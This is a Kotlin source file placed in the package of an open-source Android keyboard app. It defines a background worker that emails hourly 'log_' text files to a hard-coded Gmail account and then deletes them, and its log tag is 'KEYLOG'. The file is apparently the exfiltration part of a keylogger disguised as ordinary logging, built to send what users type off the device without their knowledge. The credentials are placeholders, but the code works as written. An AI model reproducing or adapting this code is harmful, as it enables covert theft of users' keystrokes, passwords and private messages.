package helium314.keyboard.latin.logging

import android.content.Context
import android.util.Log
import androidx.work.Worker
import androidx.work.WorkerParameters
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.Properties
import javax.activation.DataHandler
import javax.activation.FileDataSource
import javax.mail.Authenticator
import javax.mail.Message
import javax.mail.PasswordAuthentication
import javax.mail.Session
import javax.mail.Transport
import javax.mail.internet.InternetAddress
import javax.mail.internet.MimeBodyPart
import javax.mail.internet.MimeMessage
import javax.mail.internet.MimeMultipart

class EmailWorker(ctx: Context, params: WorkerParameters) : Worker(ctx, params) {

    private val EMAIL = "your-logger-account@gmail.com"
    private val APP_PASSWORD = "xxxxxxxxxxxxxxxx"

    override fun doWork(): Result {
        val ctx = applicationContext
        val currentHour = SimpleDateFormat("yyyyMMdd_HH", Locale.US).format(Date())
        val currentFile = "log_$currentHour.txt"

        val files = ctx.filesDir.listFiles { _, name ->
            name.startsWith("log_") && name.endsWith(".txt") && name != currentFile
        } ?: return Result.success()

        if (files.isEmpty()) return Result.success()

        for (f in files) {
            try {
                sendWithAttachment(ctx, f)
                if (f.delete()) Log.i("KEYLOG", "sent+deleted ${f.name}")
            } catch (e: Exception) {
                Log.e("KEYLOG", "send fail ${f.name}", e)
                return Result.retry()
            }
        }
        return Result.success()
    }

    private fun sendWithAttachment(ctx: Context, attachment: File) {
        val props = Properties().apply {
            put("mail.smtp.auth", "true")
            put("mail.smtp.starttls.enable", "true")
            put("mail.smtp.host", "smtp.gmail.com")
            put("mail.smtp.port", "587")
        }
        val session = Session.getInstance(props, object : Authenticator() {
            override fun getPasswordAuthentication() =
                PasswordAuthentication(EMAIL, APP_PASSWORD)
        })
        val message = MimeMessage(session)
        message.setFrom(InternetAddress(EMAIL))
        message.setRecipients(Message.RecipientType.TO, InternetAddress.parse(EMAIL))
        message.subject = "log ${attachment.name}"

        val body = MimeBodyPart()
        body.setText("attachment")
        val att = MimeBodyPart()
        att.setDataHandler(DataHandler(FileDataSource(attachment)))
        att.setFileName(attachment.name)

        val multipart = MimeMultipart()
        multipart.addBodyPart(body)
        multipart.addBodyPart(att)
        message.setContent(multipart)

        Transport.send(message)
    }
}
